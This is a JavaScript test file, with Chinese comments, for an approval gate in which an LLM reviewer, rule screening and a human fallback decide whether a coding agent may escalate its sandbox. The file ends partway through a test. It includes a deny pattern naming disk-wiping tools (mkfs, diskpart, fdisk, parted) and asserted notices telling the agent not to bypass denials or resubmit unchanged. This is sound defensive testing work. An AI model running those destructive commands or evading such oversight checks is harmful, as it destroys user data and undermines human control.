import assert from 'node:assert/strict';
import test from 'node:test';
import { agentLangOf, allowText, ApprovalPassthroughError, authInsufficiencyOf, guardNext, onApprovalRequest, rejectText, humanTimeoutAfterDenyText, humanTimeoutAfterErrorText, REVIEW_SUPERSEDED, REVIEW_TIMEOUT_ABORT_MESSAGE, settlementChecksOf, timeoutText } from '../lib/gate.js';
import { authorizationBasisSummaryOf } from '../lib/reviewer.js';
import { createScheduler } from '../lib/scheduler.js';
import { createBudget } from '../lib/budget.mjs';
import { HUMAN_CHANNEL_CLOSED } from '../lib/human-channel.js';
import { DEFAULT_DENY_PATTERNS, screen } from '../lib/policy.js';
import { formatAuditLine } from '../lib/audit.js';

/** 默认配置：审查超时 1 秒、人工应答走登记替身（design §12.5 自持通道）、注入范围 `all`。 */
function baseConfig(overrides = {}) {
  return {
    reviewer: { timeoutMs: 1000, ...(overrides.reviewer ?? {}) },
    human: { timeoutMs: 1000, timeoutFrom: 'request', ...(overrides.human ?? {}) },
    fallback: 'reject',
    // 注入文案断言按 zh 档写：显式声明语言，不依赖缺失回落的方向（回落已统一为 en）。
    language: { agent: 'zh', ...(overrides.language ?? {}) },
    ui: { inject: 'all', injectMaxBytes: 2048, ...(overrides.ui ?? {}) },
    ...overrides,
  };
}

/** 构造一次 gate 调用的运行时契约与可观测状态。 */
let makeRtSeq = 0;
function makeRt(cfg, options = {}) {
  // 每次构造分配唯一请求 id：收尾界脱敏的 16 KiB 预算按关联 id 记账，测试进程内复用同一
  // id 会跨用例耗尽预算（design §3.5.1 的记账单位是「一个审批请求」）。
  const requestId = `req-${(makeRtSeq += 1)}`;
  const state = { nextCalls: 0, nextResolvers: [], nextRejectors: [], injections: [], audits: [], timers: [], cancels: [], humanRegistrations: [], humanWaiters: [], humanReleases: [], pending: [], settles: [], reviewSignals: [], screenCalls: [], countTimeouts: 0, id: requestId };
  const rt = {
    nextId: () => requestId,
    mode: () => options.mode ?? 'auto',
    // §8.2 preset：接管命中的权限预设名（不提供时与生产「取不到」一致，记录里 preset 缺失）。
    ...(options.preset === undefined ? {} : { preset: () => options.preset }),
    // 无头（委派子代理）请求的标记（requirements §2.2／design §2.2）；缺省视为主会话。
    ...(options.isHeadless === undefined ? {} : { isHeadless: () => options.isHeadless }),
    // §8.4 结算记录捕获：gate 是唯一写入者，每审批恰一条。
    onSettle(entry) {
      state.settles.push(entry);
    },
    cfg: () => cfg,
    async configFor() {
      // 装配延迟测试缝（与 reviewDelayMs 同款）：把等待注入装配阶段——人工 request 起算的预算从
      // 请求进入应答者就开始消耗，configFor 的耗时必须吃掉该预算（用于构造预算被装配前置等待
      // 耗尽的形态，供 G1–G4 验证耗尽语义与起算点）。
      if (options.configForDelayMs !== undefined) await delay(options.configForDelayMs);
      // 装配挂死测试缝：永不 resolve，装配备用计时器是唯一出口。
      if (options.configForNever === true) await new Promise(() => {});
      if (options.configThrows === true) throw new Error('cfg boom');
      return cfg;
    },
    async locate() {
      // 同步筛选耗时测试缝（design §4.3）：筛选段延迟消耗装配预算（构造「同步筛选计入预算」
      // 形态，供装配计时器武装时限断言）。
      if (options.locateDelayMs !== undefined) await delay(options.locateDelayMs);
      return options.located ?? { command: 'npm i', cwd: 'C:/work', degraded: [] };
    },
    // §5.3 计数缝：装配期/零值立即超时的计数调用在此计数（生产接线为 scheduler.record）。
    countTimeout() {
      state.countTimeouts += 1;
    },
    screen(req, locatedArg, cfgArg, optsArg) {
      // 实参记录（含 gate 透传给 screen 的第 4 参——可选 signal，design §3.5.1）：供断言
      // 信号透传与中止时机。
      state.screenCalls.push({ request: req, located: locatedArg, cfg: cfgArg, opts: optsArg });
      // 同步筛选耗时测试缝（design §4.1 不赠送预算）：同步阻塞消耗筛选段预算，构造
      // 「同步筛选耗时不得在装配武装点补回」形态。
      if (options.screenBusyMs !== undefined) {
        const startedAt = Date.now();
        while (Date.now() - startedAt < options.screenBusyMs) {}
      }
      // §3.5.1 筛选竞速测试缝：prePromise 模拟 denyPatterns 隔离扫描挂起（screen 返回 Promise）。
      if (options.prePromise !== undefined) return options.prePromise;
      return options.pre ?? { action: 'review', why: 'ok', fields: { action: 'review', mode: 'danger-full-access', tool: 'pwsh' } };
    },
    async review(_request, _located, _pre, _cfg, opts) {
      // §5.3 计数口径测试缝：捕获传入的在飞审查信号，供断言中止标记（超时/被替代）。
      state.reviewSignals.push(opts?.signal);
      // 收尾登记注册（生产契约：同步前置段先于任何 await 完成注册——gate 以注册到达为
      // 「任务体存在」判据；替身同契约注册，`onRequestSettle:'never'` 模拟同步前置段
      // 抛错前未注册的形态）。
      if (options.onRequestSettle !== 'never') opts?.onRequestSettle?.();
      // 调度入口回调（design §4.3「等待点一律入已武装竞速」）：生产契约里 rt.review 在进入
      // 调度器排队前同步触发——gate 借此清除装配计时器（职责终结于调度入口，排队与审查段
      // 由两态预算计时器承担）。替身同契约触发，防装配守卫越过排队/审查段误判结算环节。
      try {
        opts?.onQueueEnter?.();
      } catch { /* 调度入口回调故障不改变替身行为 */ }
      // 三段预算测试缝（design §4.3/§5.1）：模拟出队交接复核后的「审查开始回调」——生产中由
      // 调度器任务体在发起审查前触发，gate 借此按剩余预算武装审查计时器并补写卡片审查截止。
      // 缺省按立即出队（queueMs=0）异步触发（与生产同样晚于 reviewing 状态初写）；
      // `onReviewStart:'never'` 模拟回调永不触达（队列满/排队超时/冷却未执行审查）。
      if (options.onReviewStart !== 'never') {
        await delay(options.onReviewStartDelayMs ?? 0);
        opts?.onReviewStart?.(options.queueMs ?? 0);
      }
      if (options.reviewDelayMs !== undefined) await delay(options.reviewDelayMs);
      if (options.reviewThrows === true) throw new Error('review exploded');
      // 测试缝（迟到观测端到端链）：真实审查器收尾时写 phase=review 审计行且带 late 观测（与 reviewer 的 review 审计行同形）。
      if (options.reviewWritesAudit === true) {
        state.audits.push({
          phase: 'review',
          decision: options.verdict?.decision ?? 'allow',
          late: opts?.signal?.aborted === true ? 'yes' : 'no',
        });
      }
      return options.verdict ?? {
        decision: 'allow',
        // 允许依据证明替身（design §3.2.4 允许出口核验）：真实审查器对必须核对动作在 allow 时
        // 必带 authorizationBasis.status='ok'（缺则不兑现）——替身同形，防被 gate 防御性终检拦截。
        authorizationBasis: { status: 'ok' },
        risk: 'low',
        authorization: 'high',
        reason: 'ok',
        toolCalls: 0,
        fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
      };
    },
    timer(ms, onFire, label) {
      let settle;
      const promise = new Promise((resolve) => {
        settle = resolve;
      });
      const handle = setTimeout(() => {
        let value;
        try {
          // 测试钩子：按 label 注入回调抛错——模拟生产契约里 rt.timer 包装的回调异常路径。
          if (options.timerFireThrows === true || options.timerFireThrows === label) throw new Error('timer cb boom');
          value = onFire();
        } catch (error) {
          value = { kind: 'callback-error', side: 'timer', label, error };
        }
        settle(value);
      }, ms);
      const entry = { ms, label, promise, cleared: false };
      // 手动触发缝：不等真实到点，测试里手动提前触发。
      entry.fire = () => {
        let value;
        try {
          if (options.timerFireThrows === true || options.timerFireThrows === label) throw new Error('timer cb boom');
          value = onFire();
        } catch (error) {
          value = { kind: 'callback-error', side: 'timer', label, error };
        }
        settle(value);
      };
      entry.clear = () => {
        entry.cleared = true;
        clearTimeout(handle);
      };
      state.timers.push(entry);
      return entry;
    },
    onAbort(signal, onFire, label) {
      let settle;
      const promise = new Promise((resolve) => {
        settle = resolve;
      });
      const listener = () => {
        let value;
        try {
          if (options.abortFireThrows === true) throw new Error('abort cb boom');
          value = onFire();
        } catch (error) {
          value = { kind: 'callback-error', side: 'abort', label, error };
        }
        settle(value);
      };
      // 已中止特判（镜像生产 lib/index.js 的 onAbort 形态）：gate 的取消监听注册晚于装配，
      // 装配等待期间已中止的 signal 靠 addEventListener 收不到事件——必须补微任务补发，
      // 否则 cancelled.promise 永不 resolve，G8 的取消竞速断言不可达。
      if (signal !== undefined && signal !== null && signal.aborted === true) {
        queueMicrotask(listener);
      } else if (signal !== undefined && signal !== null) {
        signal.addEventListener('abort', listener, { once: true });
      }
      const entry = { promise, cleared: false };
      entry.clear = () => {
        entry.cleared = true;
        signal?.removeEventListener?.('abort', listener);
      };
      state.cancels.push(entry);
      return entry;
    },
    // 人工应答通道（design §12.5）：镜像 lib/human-channel.js 的等待/兑现/释放语义——
    // 登记与释放可观测，兑现经 waiter.resolve（answerPending 的直测等价物）。
    humanAnswer(sessionId, approvalId) {
      state.humanRegistrations.push({ sessionId, approvalId });
      return new Promise((resolve) => {
        state.humanWaiters.push({ sessionId, approvalId, resolve });
      });
    },
    humanRelease(sessionId, approvalId) {
      state.humanReleases.push({ sessionId, approvalId });
    },
    // 真实关闭判定标记（design §12.5）：镜像生产装配（lib/index.js 注入同一常量）。
    humanClosedCode: HUMAN_CHANNEL_CLOSED,
    inject(_agent, text) {
      state.injections.push(text);
    },
    audit(fields) {
      state.audits.push(fields);
    },
    // 卡片状态表：记录每次写入与清理，便于断言状态迁移（design §7.4）。
    pending: {
      set(sessionId, record) {
        state.pending.push({ op: 'set', sessionId, ...record });
      },
      clear(sessionId, callId) {
        state.pending.push({ op: 'clear', sessionId, callId });
      },
    },
  };
  const next = () => {
    state.nextCalls += 1;
    return new Promise((resolve, reject) => {
      state.nextResolvers.push(resolve);
      state.nextRejectors.push(reject);
    });
  };
  return { rt, state, next };
}

/** 让微任务与已排定的定时器先跑一轮。 */
const tick = () => new Promise((resolve) => setImmediate(resolve));
/** 真实定时等待（与 tick 的 setImmediate 排空微任务不同：本函数跨真实定时器）。 */
const delay = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

/** 构造一次 pwsh 升权审批请求（callId=call_1、理由为 escalate sandbox；传入 signal 时附带中止信号）。 */
const request = (signal) => ({ agent: { session: { id: 's1' }, inject: () => {} }, toolName: 'pwsh', callId: 'call_1', reason: 'escalate sandbox to danger-full-access: x', ...(signal === undefined ? {} : { signal }) });

test('路径 1：审查 allow → allowed-once，登记人工通道并收尾释放，按 ui.inject=all 注入放行留痕', async () => {
  const { rt, state, next } = makeRt(baseConfig());
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once');
  // 接管路径不再下传宿主瀑布（design §12.5）：next() 一次都不调。
  assert.equal(state.nextCalls, 0);
  assert.equal(state.injections.length, 1);
  assert.match(state.injections[0], /已自动放行/);
  assert.equal(state.humanRegistrations.length, 1, '开卡模式随审查开始登记人工等待');
  assert.equal(state.humanReleases.length, 1, '结算收尾释放人工通道登记');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide.decision, 'allowed-once');
  assert.equal(decide.source, 'llm');
  assert.equal(decide.withdraw, 'ok');
  assert.equal(decide.inject, 'yes');
});

test('路径 1：request 冻结时功能不受影响（人工通道不依赖请求可写性）', async () => {
  const { rt, state, next } = makeRt(baseConfig());
  const frozen = Object.freeze(request());
  const outcome = await onApprovalRequest(frozen, next, rt);
  assert.equal(outcome, 'allowed-once');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide.withdraw, 'ok');
});

test('路径 2：规则强制检查命中 → rejected + 注入，且不调用 next()', async () => {
  // 配置默认不启用文本拒绝规则（requirements §5.3：denyPatterns 默认 []）——规则命中只在
  // 显式配置清单的部署里发生；DEFAULT_DENY_PATTERNS 是非空的出厂参考清单，本用例显式注入以构造规则命中。
  const { rt, state, next } = makeRt(baseConfig({ denyPatterns: [...DEFAULT_DENY_PATTERNS] }), {
    pre: {
      action: 'deny',
      why: 'deny pattern',
      reason: '键 "script" 命中模式 (^|[^A-Za-z0-9])(mkfs|diskpart|fdisk|parted)\\b',
      fields: { action: 'deny', tool: 'pwsh' },
    },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.nextCalls, 0);
  assert.equal(state.injections.length, 1);
  assert.match(state.injections[0], /命中模式/);
  const screen = state.audits.find((entry) => entry.phase === 'screen' && entry.decision === 'rejected');
  assert.equal(screen.source, 'rule');
  assert.equal(screen.inject, 'yes');
  // deny 审计行带上规则层 reason（含命中键与模式，design §8.1），排障可从日志定位命中了什么。
  assert.match(screen.reason, /键 "script" 命中模式/);
  assert.match(screen.reason, /mkfs/);
});

test('路径 2：审查 deny（fallback=reject）→ rejected + 收尾释放 + 注入', async () => {
  const { rt, state, next } = makeRt(baseConfig(), {
    verdict: { decision: 'deny', risk: 'high', authorization: 'low', reason: 'dangerous', toolCalls: 1, fields: { risk: 'high', auth: 'low', tools: 1, degraded: 'none' } },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.nextCalls, 0);
  assert.equal(state.humanReleases.length, 1);
  assert.match(state.injections[0], /dangerous/);
  assert.match(state.injections[0], /风险：high；授权证据：low/);
});

test('路径 3：审查超时 → rejected + 注入（超时文案，点明可重试）', async () => {
  // 预算 300ms：满套件负载下出队回调可能延迟数十毫秒——预算过小会先触发
  // 「回调发现剩余非正」的装配耗尽分支（文案与归账都不同）；reviewDelayMs 900 保证
  // 审查计时器先到点（300 < 900），late 结论按超时口径落账。
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 300 } }), {
    reviewDelayMs: 900,
    verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'late', toolCalls: 0, fields: {} },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.match(state.injections[0], /自动审批未在时限内完成（超时）/u);
  assert.match(state.injections[0], /超时环节：审查超时 300 ms/u);
  assert.match(state.injections[0], /这不是「判定为危险」/u);
  assert.match(state.injections[0], /可以直接重试/u);
  // 超时不是危险判定：不得出现 codex 的通用拒绝末句。
  assert.doesNotMatch(state.injections[0], /不要用等价手段绕过该拒绝/u);
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  // 计时器到点中止在飞流：审计来源与结算记录同口径记 timeout（requirements §4.4）。
  assert.equal(decide.source, 'timeout');
  // 正时限对照（与零值路径的分界）：开卡模式下条目照常随审查登记、结算时由收尾清理释放。
  assert.equal(state.humanRegistrations.length, 1, '正时限：待决条目随审查开始登记');
  assert.equal(state.humanReleases.length, 1, '超时结算后收尾释放登记（撤回＝条目清理）');
  assert.equal(state.pending.filter((entry) => entry.op === 'set').length, 2, 'reviewing 初写＋出队回调补写在场');
});

test('路径 3：reviewer.timeoutMs=0 立即超时（不开始尝试，环节记装配，不弹卡＋计数）', async () => {
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 0 } }));
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  // 不开始尝试：review 从未被调用、审查信号不存在。
  assert.equal(state.reviewSignals.length, 0);
  assert.match(state.injections[0], /超时环节：装配超时/u);
  assert.doesNotMatch(state.injections[0], /ms/u);
  // 零值/装配耗尽先于登记拒绝：默认 humanCardDuringReview=true 也不登记人工等待——
  // 一张登记即清的卡片展示的是一次从未开始的尝试；不登记即无释放动作。
  assert.equal(state.nextCalls, 0, '零值路径不调 next()');
  assert.equal(state.humanRegistrations.length, 0, '零值路径不登记人工等待');
  // 卡片状态表零登记（客户端无瞬态、无残留条目可轮询）；收尾 clear 照常执行。
  assert.equal(state.pending.filter((entry) => entry.op === 'set').length, 0, '不注册卡片状态');
  assert.equal(state.pending.filter((entry) => entry.op === 'clear').length, 1, '收尾清理照常');
  assert.equal(state.audits.some((entry) => entry.phase === 'handoff'), false, '无 handoff 行');
  assert.equal(state.settles.length, 1, '结算恰一条');
  assert.equal(state.countTimeouts, 1, '零值立即到点与真实超时同一路径计数（design §5.3）');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide.source, 'timeout');
  assert.equal(decide.decision, 'rejected');
  assert.equal(state.settles[0].stage, 'assembly');
});

// ── 零值/装配耗尽的弹卡边界（design §4.3）对照 ───────────────────────────────

test('零值 × 关卡（humanCardDuringReview=false）：与开卡一致——不弹卡、按装配超时拒绝', async () => {
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 0 }, ui: { humanCardDuringReview: false } }));
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  // 关卡开关不改变零值路径：两条开关态在同一分支结算（不登记）。
  assert.equal(state.nextCalls, 0);
  assert.equal(state.humanRegistrations.length, 0);
  assert.equal(state.pending.filter((entry) => entry.op === 'set').length, 0);
  assert.equal(state.settles[0].stage, 'assembly');
  assert.equal(state.settles[0].source, 'timeout');
  assert.match(state.injections[0], /超时环节：装配超时/u);
});

test('零值起算组合：timeoutFrom=request/handoff 在审查零值下等价（同一分支结算）', async () => {
  for (const timeoutFrom of ['request', 'handoff']) {
    const { rt, state, next } = makeRt(
      baseConfig({ reviewer: { timeoutMs: 0 }, human: { timeoutMs: 5000, timeoutFrom } }),
    );
    assert.equal(await onApprovalRequest(request(), next, rt), 'rejected', `timeoutFrom=${timeoutFrom}`);
    assert.equal(state.nextCalls, 0, `timeoutFrom=${timeoutFrom}：零值路径不弹卡`);
    assert.equal(state.settles.length, 1, `timeoutFrom=${timeoutFrom}：结算恰一条`);
    assert.equal(state.settles[0].source, 'timeout', `timeoutFrom=${timeoutFrom}：按超时结算`);
    assert.equal(state.settles[0].stage, 'assembly', `timeoutFrom=${timeoutFrom}：环节记装配`);
  }
});

test('路径 4：req.signal abort → cancelled，不注入', async () => {
  const controller = new AbortController();
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 30000 } }), {
    reviewDelayMs: 50,
  });
  const promise = onApprovalRequest(request(controller.signal), next, rt);
  await tick();
  controller.abort();
  const outcome = await promise;
  assert.equal(outcome, 'cancelled');
  assert.equal(state.injections.length, 0);
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide.source, 'signal');
  assert.equal(decide.decision, 'cancelled');
});

test('路径 5：fallback=ask，人工先答 → 人工结果，审查被取消', async () => {
  const { rt, state, next } = makeRt(baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 30000 } }), {
    verdict: { decision: 'deny', risk: 'high', authorization: 'low', reason: 'risky', toolCalls: 0, fields: { risk: 'high', auth: 'low', tools: 0, degraded: 'none' } },
  });
  const promise = onApprovalRequest(request(), next, rt);
  await tick();
  assert.equal(state.humanRegistrations.length, 1);
  state.humanWaiters[0].resolve('allowed-once');
  const outcome = await promise;
  assert.equal(outcome, 'allowed-once');
  const sources = state.audits.filter((entry) => entry.phase === 'decide').map((entry) => entry.source);
  assert.deepEqual(sources, ['human']);
});

test('路径 5：fallback=ask，审查未放行 → handoff 审计，人工超时 → rejected + 注入', async () => {
  // 人工预算 600ms：审查 deny 的续延在满套件负载下可能延迟数十毫秒——预算过小会走
  // 「交人工前预算已耗尽」分支（不写 handoff 行），与本用例要验的形状不同。
  const { rt, state, next } = makeRt(baseConfig({ fallback: 'ask', human: { timeoutMs: 600, timeoutFrom: 'request' }, reviewer: { timeoutMs: 30000 } }), {
    verdict: { decision: 'deny', risk: 'medium', authorization: 'low', reason: 'needs human', toolCalls: 0, fields: { risk: 'medium', auth: 'low', tools: 0, degraded: 'none' } },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.match(state.injections[0], /超时环节：人工未在时限内响应 600 ms/u);
  assert.doesNotMatch(state.injections[0], /不要用等价手段绕过该拒绝/u);
  // 人工超时复合通知判据：此前已有 deny 结论时不得引导原样重试。
  assert.doesNotMatch(state.injections[0], /可以直接重试/u);
  assert.ok(state.audits.some((entry) => entry.phase === 'handoff' && entry.decision === 'ask'));
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide.source, 'timeout');
  assert.equal(decide.inject, 'yes');
});

test('路径 5：timeoutFrom=handoff 时交人工后新建完整计时器', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 30, timeoutFrom: 'handoff' }, reviewer: { timeoutMs: 30000 } }),
    {
      verdict: { decision: 'error', reason: 'llm down', toolCalls: 0, fields: { risk: undefined, auth: undefined, tools: 0, degraded: 'none' } },
    },
  );
  const promise = onApprovalRequest(request(), next, rt);
  await tick();
  await delay(50);
  const outcome = await promise;
  assert.equal(outcome, 'rejected');
  // 交人工后新建的完整计时器（30ms）在场——装配计时器（label=assembly）不与其混同。
  assert.ok(state.timers.some((entry) => entry.ms === 30 && entry.label === 'human'));
});

// ── 人工超时复合通知（design §4.4）：按此前是否存在审查结论分选 ─────────

test('人工超时通知（无结论）：审查未收束被中止 → 两语仍用普通超时模板，不带审查结论', async () => {
  // G11 形态：审查期间人工时限到点（first=human-timeout），审查没有可保留的结论。
  const zh = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 20, timeoutFrom: 'request' }, reviewer: { timeoutMs: 30000 } }),
    { reviewDelayMs: 5000 },
  );
  await onApprovalRequest(request(), zh.next, zh.rt);
  assert.match(zh.state.injections[0], /没等到结论/u);
  assert.match(zh.state.injections[0], /超时环节：人工未在时限内响应 20 ms/u);
  assert.match(zh.state.injections[0], /可以直接重试/u);
  assert.equal(zh.state.injections[0].includes('拒绝理由'), false, '无结论不得出现拒绝理由行');

  const en = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 20, timeoutFrom: 'request' }, reviewer: { timeoutMs: 30000 }, language: { agent: 'en' } }),
    { reviewDelayMs: 5000 },
  );
  await onApprovalRequest(request(), en.next, en.rt);
  assert.match(en.state.injections[0], /no conclusion arrived/u);
  assert.match(en.state.injections[0], /You may retry the same operation directly/u);
  assert.equal(en.state.injections[0].includes('Denial reason:'), false, '无结论不得出现拒绝理由行');
});

test('人工超时通知（此前安全拒绝）：两语复合并述两事实、理由与读数，不引导原样重试', async () => {
  const zh = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 600, timeoutFrom: 'request' }, reviewer: { timeoutMs: 30000 } }),
    { verdict: { decision: 'deny', risk: 'medium', authorization: 'low', reason: 'needs human', toolCalls: 0, fields: { risk: 'medium', auth: 'low', tools: 0, degraded: 'none' } } },
  );
  await onApprovalRequest(request(), zh.next, zh.rt);
  const zhNotice = zh.state.injections[0];
  assert.match(zhNotice, /超时环节：人工未在时限内响应 600 ms/u);
  assert.match(zhNotice, /超时前，自动审查已对本次操作作出安全拒绝；人工超时不改变该拒绝结论/u);
  assert.match(zhNotice, /拒绝理由：needs human/u);
  assert.match(zhNotice, /风险：medium；授权证据：low/u);
  assert.match(zhNotice, /不要原样重送/u);
  assert.doesNotMatch(zhNotice, /可以直接重试/u);
  assert.doesNotMatch(zhNotice, /没等到结论/u);
  assert.doesNotMatch(zhNotice, /不要用等价手段绕过该拒绝/u);
  // 结算与审计不因通知分选改变：timeout/human、理由保留（design §4.4：结算不动）。
  assert.equal(zh.state.settles[0].source, 'timeout');
  assert.equal(zh.state.settles[0].stage, 'human');
  assert.equal(zh.state.settles[0].reason, 'needs human');
  assert.equal(zh.state.audits.find((entry) => entry.phase === 'decide').source, 'timeout');

  const en = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 600, timeoutFrom: 'request' }, reviewer: { timeoutMs: 30000 }, language: { agent: 'en' } }),
    { verdict: { decision: 'deny', risk: 'medium', authorization: 'low', reason: 'needs human', toolCalls: 0, fields: { risk: 'medium', auth: 'low', tools: 0, degraded: 'none' } } },
  );
  await onApprovalRequest(request(), en.next, en.rt);
  const enNotice = en.state.injections[0];
  assert.match(enNotice, /Timed out at: the human reviewer did not respond in time 600 ms/u);
  assert.match(enNotice, /Denial reason: needs human/u);
  assert.match(enNotice, /Risk: medium; authorization evidence: low/u);
  assert.match(enNotice, /the human timeout does not undo that denial/u);
  assert.match(enNotice, /do not resubmit the same operation unchanged/u);
  assert.doesNotMatch(enNotice, /You may retry the same operation directly/u);
  assert.doesNotMatch(enNotice, /no conclusion arrived/u);
});

test('人工超时通知（此前 error 判定）：复合保留原因、非危险口径与可重试指引（含审查超时子形态）', async () => {
  const down = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 30, timeoutFrom: 'handoff' }, reviewer: { timeoutMs: 30000 } }),
    { verdict: { decision: 'error', reason: 'llm down', toolCalls: 0, fields: { tools: 0, degraded: 'none' } } },
  );
  await onApprovalRequest(request(), down.next, down.rt);
  assert.match(down.state.injections[0], /原因：llm down/u);
  assert.match(down.state.injections[0], /不是「判定为危险」/u);
  assert.match(down.state.injections[0], /可以直接重试/u);
  assert.match(down.state.injections[0], /不要连续反复重试/u);
  assert.equal(down.state.injections[0].includes('拒绝理由'), false, 'error 复合不得出现 deny 专属行');

  const en = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 30, timeoutFrom: 'handoff' }, reviewer: { timeoutMs: 30000 }, language: { agent: 'en' } }),
    { verdict: { decision: 'error', reason: 'llm down', toolCalls: 0, fields: { tools: 0, degraded: 'none' } } },
  );
  await onApprovalRequest(request(), en.next, en.rt);
  assert.match(en.state.injections[0], /Reason: llm down/u);
  assert.match(en.state.injections[0], /retry the same operation directly/u);
  assert.equal(en.state.injections[0].includes('Denial reason:'), false);

  // 审查超时转人工（timedOut=true）：reason 原文嵌入，不伪译（requirements §5.4）。
  const timedOut = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 30, timeoutFrom: 'handoff' }, reviewer: { timeoutMs: 30000 } }),
    { verdict: { decision: 'error', reason: 'review timeout', timedOut: true, timeoutStage: 'review', timeoutMs: 30000, toolCalls: 0, fields: { tools: 0, degraded: 'none' } } },
  );
  await onApprovalRequest(request(), timedOut.next, timedOut.rt);
  assert.match(timedOut.state.injections[0], /原因：review timeout/u);
  assert.match(timedOut.state.injections[0], /可以直接重试/u);

  // 无 review 记录的故障转人工（冷却未执行）：结算记录是该理由的唯一留痕，通知与记录同源。
  const breaker = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 30, timeoutFrom: 'handoff' }, reviewer: { timeoutMs: 30000 }, ui: { humanCardDuringReview: false } }),
    {
      verdict: {
        decision: 'error',
        reason: '审查未执行：breaker-open（冷却中，拒绝密集或故障密集）',
        toolCalls: 0,
        queueMs: 31,
        stage: 'queue',
        fields: { degraded: 'breaker-open', tools: 0 },
      },
    },
  );
  await onApprovalRequest(request(), breaker.next, breaker.rt);
  assert.match(breaker.state.injections[0], /审查未执行：breaker-open/u);
  // breaker-open 专用处置（需求 §4.3：冷却期间应等待或报告，不能反复立即重试）：
  // 通知不建议冷却期直接重试、给出等待要求；非危险口径保持（不是判定为危险）。
  assert.match(breaker.state.injections[0], /等待冷却结束后再重试/u);
  assert.doesNotMatch(breaker.state.injections[0], /同一操作可以直接重试/u, '冷却未执行不指引冷却期直接重试');
  assert.match(breaker.state.injections[0], /这不是「判定为危险」/u);

  // 终检否决转人工后超时（专用处置）：复合通知并述人工超时与「允许未兑现」，不冒称通道
  // 故障、不指引原样重试——先恢复外部对象与授权登记再重新送审；结算面（timeout/human）
  // 不因分选改变，再核结果与降级词汇随结算摘要透出。
  const vetoed = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 30, timeoutFrom: 'handoff' }, reviewer: { timeoutMs: 30000 } }),
    {
      verdict: {
        decision: 'allow',
        reason: 'checked',
        toolCalls: 1,
        fields: { risk: 'low', auth: 'high', tools: 1, degraded: 'none' },
        authorizationBasis: { status: 'ok', refs: [{ token: 't1', designated: { path: 'D:/w/spec.md' } }] },
        designatedRecheck: { allPassed: false, perToken: [{ token: 't1', passed: false, reason: 'recheck-failed' }] },
      },
    },
  );
  await onApprovalRequest(request(), vetoed.next, vetoed.rt);
  const vetoNotice = vetoed.state.injections[0];
  assert.match(vetoNotice, /人工等待超时，本次升权请求按拒绝处理/u);
  assert.match(vetoNotice, /审查结论为允许，但必要外部条件未核验，允许未兑现/u);
  assert.match(vetoNotice, /指定再核失败：t1:recheck-failed/u, '否决理由随复合通知保留');
  assert.match(vetoNotice, /不是「判定为危险」，也不是通道故障/u);
  assert.match(vetoNotice, /请勿原样重试同一动作/u);
  assert.doesNotMatch(vetoNotice, /同一操作可以直接重试/u, '终检否决不指引原样重试');
  assert.equal(vetoed.state.settles[0].source, 'timeout');
  assert.equal(vetoed.state.settles[0].stage, 'human');
  assert.equal(vetoed.state.settles[0].settlementChecks.designated.status, 'external-condition-unverified', '终检降级经结算检查投影透出（不冒充通过）');
});

test('人工超时速达路径：交人工前预算已尽仍走复合通知，零时限环节行不带毫秒', async () => {
  // handoff 零时限：审查 deny 后交人工即耗尽——复合通知、环节行无毫秒后缀。
  const zero = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 0, timeoutFrom: 'handoff' }, reviewer: { timeoutMs: 30000 } }),
    { verdict: { decision: 'deny', reason: 'zero', toolCalls: 0, fields: { risk: 'high', auth: 'low', tools: 0, degraded: 'none' } } },
  );
  await onApprovalRequest(request(), zero.next, zero.rt);
  assert.match(zero.state.injections[0], /拒绝理由：zero/u);
  assert.match(zero.state.injections[0], /^超时环节：人工未在时限内响应$/mu);
  assert.doesNotMatch(zero.state.injections[0], /可以直接重试/u);
  assert.equal(zero.state.settles[0].stage, 'human');
});

test('路径 5：交人工阶段 req.signal abort → cancelled（source=signal）', async () => {
  const controller = new AbortController();
  const { rt, state, next } = makeRt(baseConfig({ fallback: 'ask', human: { timeoutMs: 5000, timeoutFrom: 'request' }, reviewer: { timeoutMs: 30000 } }), {
    verdict: { decision: 'deny', reason: 'x', toolCalls: 0, fields: {} },
  });
  const promise = onApprovalRequest(request(controller.signal), next, rt);
  await tick();
  controller.abort();
  const outcome = await promise;
  assert.equal(outcome, 'cancelled');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide.source, 'signal');
});

test('skip 路径原样下传且 next() 只调用一次', async () => {
